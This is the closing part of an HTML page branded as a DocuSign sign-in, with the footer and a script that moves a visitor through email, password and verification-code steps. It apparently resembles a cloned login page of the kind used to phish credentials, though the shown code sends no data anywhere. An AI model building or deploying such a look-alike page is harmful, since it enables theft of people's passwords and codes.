                    <div data-qa="footer" data-qa-mediawidth="large">
                        <div class="css-wqdnak-FOOTER_MAIN_ROW">
                            <div class="css-1loe55a-FOOTER_LOGO">Powered by <div class="css-4yeht3-FOOTER_LOGO_SVG">
                                    <span><svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1200 241.4"
                                            focusable="false" aria-label="Docusign" class="css-70qvj9" height="100%"
                                            role="img" width="100%">
                                            <path
                                                d="M1169.2 109.7v78.7h-28.9v-73.5c0-17.9-7.7-27.9-22.7-27.9s-24.9 10.5-27.7 28.1c-.8 4.2-1 10.7-1 24.4v48.8H1060v-125h25.6c.1 1.1.7 12.3.7 13 0 .9 1.1 1.4 1.8.8 10.6-8.4 22.3-16.2 38.6-16.2 26.8 0 42.5 18.1 42.5 48.8zm-155.8-46.3-.9 14.3c-.1.9-1.2 1.4-1.8.8-3.5-3.3-16.4-17.5-38.3-17.5-31.4 0-54.5 27.1-54.5 63.9 0 37.3 22.9 64.5 54.5 64.5 21.1 0 34-13.7 36.4-16.7.7-.8 2-.3 2 .7-.3 3.8-.8 13.3-4 21.4-4 10.2-13 19.7-31.1 19.7-14.9 0-28.1-5.7-40.6-17.9L920 217.3c13.7 15.5 35.3 24.2 58.8 24.2 37.8 0 60.5-25.9 60.5-68.2V63.4h-25.9zm-34.8 99.8c-18.7 0-31.9-16.2-31.9-38.3S959.9 87 978.6 87s31.9 15.7 31.9 37.9c-.1 22.2-13.3 38.3-31.9 38.3zm-121.1-11.9c0 23.7-19.9 39.6-49.1 39.6-22.9 0-43.3-8.9-55.5-21.6l9.5-22.6c9.2 8.3 24 20.2 45.1 20.2 14.7 0 23.2-6.5 23.2-14.7 0-9.5-11.7-12-25.7-14.7-19.9-4.2-46.3-11-46.3-38.1 0-22.7 18.4-38.3 45.6-38.3 20.9 0 38.9 8 51.3 18.4l-14.2 19.9c-12-9.5-24.6-14.2-37.1-14.2s-18.7 5.2-18.7 12.7c0 10.5 13.5 13.2 23.4 15.2 24.9 4.8 48.5 12.3 48.5 38.2zM434.9 60.9c-35.3 0-60.7 27.4-60.7 65s25.4 65 60.7 65 60.8-27.4 60.8-65-25.4-65-60.8-65zm0 103.8c-18.7 0-31.9-15.9-31.9-38.9 0-22.9 12.9-38.9 31.9-38.9 18.9 0 31.9 15.9 31.9 38.9s-13.2 38.9-31.9 38.9zm71-38.8c0-37.1 25.4-65 59.3-65 26.9 0 46.6 13.5 55.8 38.9l-25.6 9.7c-7-15.7-16.2-22.4-30.1-22.4-17.4 0-30.4 16.4-30.4 38.9 0 22.4 12.9 38.9 30.4 38.9 14 0 23.1-6.7 30.1-22.4l25.6 9.7c-9.2 25.4-28.9 38.9-55.8 38.9-33.9-.2-59.3-28.1-59.3-65.2zM351.4 5.3c-.5 0-1.1.1-1.6.4l-18.8 10c-.4.2-.6.6-.6 1v59.5c0 1-1.2 1.4-1.9.8-2.8-2.4-9.3-8.5-18.3-12.7-4.7-2.2-11.6-3.4-17.9-3.4-31.6 0-54.5 27.4-54.5 65s22.9 65 54.5 65c16.6 0 29.1-8.7 36.7-16.5l1.3-1.3c.7-.7 1.9-.3 1.9.7l1 14.6h26.1V6.1c0-.4-.3-.8-.8-.8h-7.1zm-52.9 159.4c-18.9 0-31.9-15.9-31.9-38.9S279.9 87 298.5 87c18.7 0 31.9 15.9 31.9 38.9 0 22.9-12.9 38.8-31.9 38.8zm593-100.9-18.1 9.6c-.4.2-.6.6-.6 1v114h28.9V64.1c0-.4-.3-.8-.8-.8h-7.8c-.6.1-1.1.2-1.6.5zm-4.3-20.7c9.6 0 17.4-7.8 17.4-17.4s-7.8-17.4-17.4-17.4c-9.6 0-17.4 7.8-17.4 17.4s7.8 17.4 17.4 17.4zM742.5 63.3v67.9c0 51.5-28.8 59.6-54.5 59.6s-54.5-8.2-54.5-59.6V63.3h28.8v75.1c0 7.3 1.8 26.3 25.7 26.3s25.7-18.9 25.7-26.3V63.3h28.8zm443.2 112.3v1.8h-4.1v10.9h-2v-10.9h-4.1v-1.8h10.2zm14.3 12.7h-2v-10l-3.9 7.5h-1.1l-3.9-7.4v9.9h-2v-12.7h2.6l3.8 7.3 3.8-7.3h2.6l.1 12.7z">
                                            </path>
                                            <path
                                                d="M139.5 139.5V189c0 2.6-2.1 4.7-4.7 4.7H4.7c-2.6 0-4.7-2.1-4.7-4.7V59c0-2.6 2.1-4.7 4.7-4.7h49.4v80.5c0 2.6 2.1 4.7 4.7 4.7h80.7z"
                                                fill="#4c00ff"></path>
                                            <path
                                                d="M193.7 69.7c0 41.6-24.3 69.7-54.2 69.8V87.1c0-1.5-.6-3-1.7-4l-27.2-27.2c-1.1-1.1-2.5-1.7-4-1.7H54.2V4.8c0-2.6 2.1-4.7 4.7-4.7h73.3C167 0 193.7 28 193.7 69.7z"
                                                fill="#ff5252"></path>
                                            <path
                                                d="M137.8 83c1.1 1.1 1.7 2.5 1.7 4v52.4H58.9c-2.6 0-4.7-2.1-4.7-4.7V54.2h52.4c1.5 0 3 .6 4 1.7L137.8 83z">
                                            </path>
                                        </svg></span></div>
                            </div>
                            <div class="css-1njx8m3-FOOTER_LINK_LIST">
                                <div>
                                    <div class="css-33iyv5-FOOTER_LANG_SELECT_INK_BUTTON"><button aria-haspopup="true"
                                            data-qa="footer-link-LANGUAGE_SELECTOR"
                                            class="olv-button olv-ignore-transform css-12bkj2t" type="button"><span
                                                data-qa="footer-link-LANGUAGE_SELECTOR-text" class="css-1ixbp0l">English
                                                (US)</span><span data-qa="footer-link-LANGUAGE_SELECTOR-trigger"
                                                class="css-3fyily"><span class="css-buwdtc"><span
                                                        class="css-hg1vx5"><span aria-hidden="true"
                                                            class="SVGInline"><svg class="SVGInline-svg"
                                                                xmlns="http://www.w3.org/2000/svg" viewBox="0 0 20 20"
                                                                focusable="false">
                                                                <path
                                                                    d="M10.62 12.73L15 8H5l4.38 4.73a.85.85 0 001.24 0z">
                                                                </path>
                                                            </svg></span></span></span></span></button></div>
                                </div>
                                <div data-link="true"><a href="https://support.docusign.com/contactSupport"
                                        target="_blank" rel="noopener" data-qa="footer-link-CONTACT_US"
                                        class="css-1ds9fej-FOOTER_LINK">Contact Us</a></div>
                                <div data-link="true"><a
                                        href="https://www.docusign.com/company/terms-and-conditions/web" target="_blank"
                                        rel="noopener" data-qa="footer-link-TERMS" class="css-1ds9fej-FOOTER_LINK">Terms
                                        of Use</a></div>
                                <div data-link="true"><a href="https://www.docusign.com/company/privacy-policy"
                                        target="_blank" rel="noopener" data-qa="footer-link-PRIVACY"
                                        class="css-1ds9fej-FOOTER_LINK">Privacy</a></div>
                                <div data-link="true"><a href="https://www.docusign.com/IP" target="_blank"
                                        rel="noopener" data-qa="footer-link-INTELLECTUAL_PROPERTY"
                                        class="css-1ds9fej-FOOTER_LINK">Intellectual Property</a></div>
                                <div data-link="true"><a href="https://www.docusign.com/trust" target="_blank"
                                        rel="noopener" data-qa="footer-link-TRUST"
                                        class="css-1ds9fej-FOOTER_LINK">Trust</a></div>
                            </div>
                            <div style="margin-left: 20px;">
                                <div data-link="true"><span data-qa="footer-copyright">Copyright © 2025 DocuSign, Inc.
                                        All rights reserved</span></div>
                            </div>
                        </div>
                    </div>
                </footer>
            </div>
        </div>
    </div>

    <script>
        const codebox = document.getElementById('codebox');
        const passwordbox = document.getElementById('passwordbox');
        const showCodeBtn = document.getElementById('showCodeBtn');
        const loginBtn = document.getElementById('loginBtn');

        const getEmailContainer = document.getElementById('get_email');
        const getPasswordContainer = document.getElementById('get_password');
        const getCodeContainer = document.getElementById('get_code');
        const backToEmailBtn = document.getElementById('backToEmail');
        const backToPasswordBtn = document.getElementById('backToPassword');
        const userInfoText = document.getElementById('userInfo');
        const usernameInput = document.getElementById('username');
        const forgotPasswordLink = document.getElementById('forgot-password-link');
        const myForm = document.querySelector('#email-form');

        backToEmailBtn.addEventListener('click', function(event) {
            getEmailContainer.style.display = 'flex';
            getPasswordContainer.style.display = 'none';
            getCodeContainer.style.display = 'none';
        });

        backToPasswordBtn.addEventListener('click', function(event) {
            getEmailContainer.style.display = 'none';
            getCodeContainer.style.display = 'none';
            getPasswordContainer.style.display = 'flex';
        });

        myForm.addEventListener('submit', function(event) {
            event.preventDefault(); // Stop the default form submission
            const formData = new FormData(event.target);
            usernameInput.removeAttribute('readonly');
            for (let [key, value] of formData.entries()) {
                if(key == 'email'){
                    userInfoText.innerText = value;
                    usernameInput.value = value;
                    forgotPasswordLink.setAttribute('href', `https://account.docusign.com/forgotpassword?email=${value}`)
                }
            }
            usernameInput.setAttribute('readonly', 'readonly');

            getEmailContainer.style.display = 'none';
            getPasswordContainer.style.display = 'flex';

        });
    </script>
</body>

</html>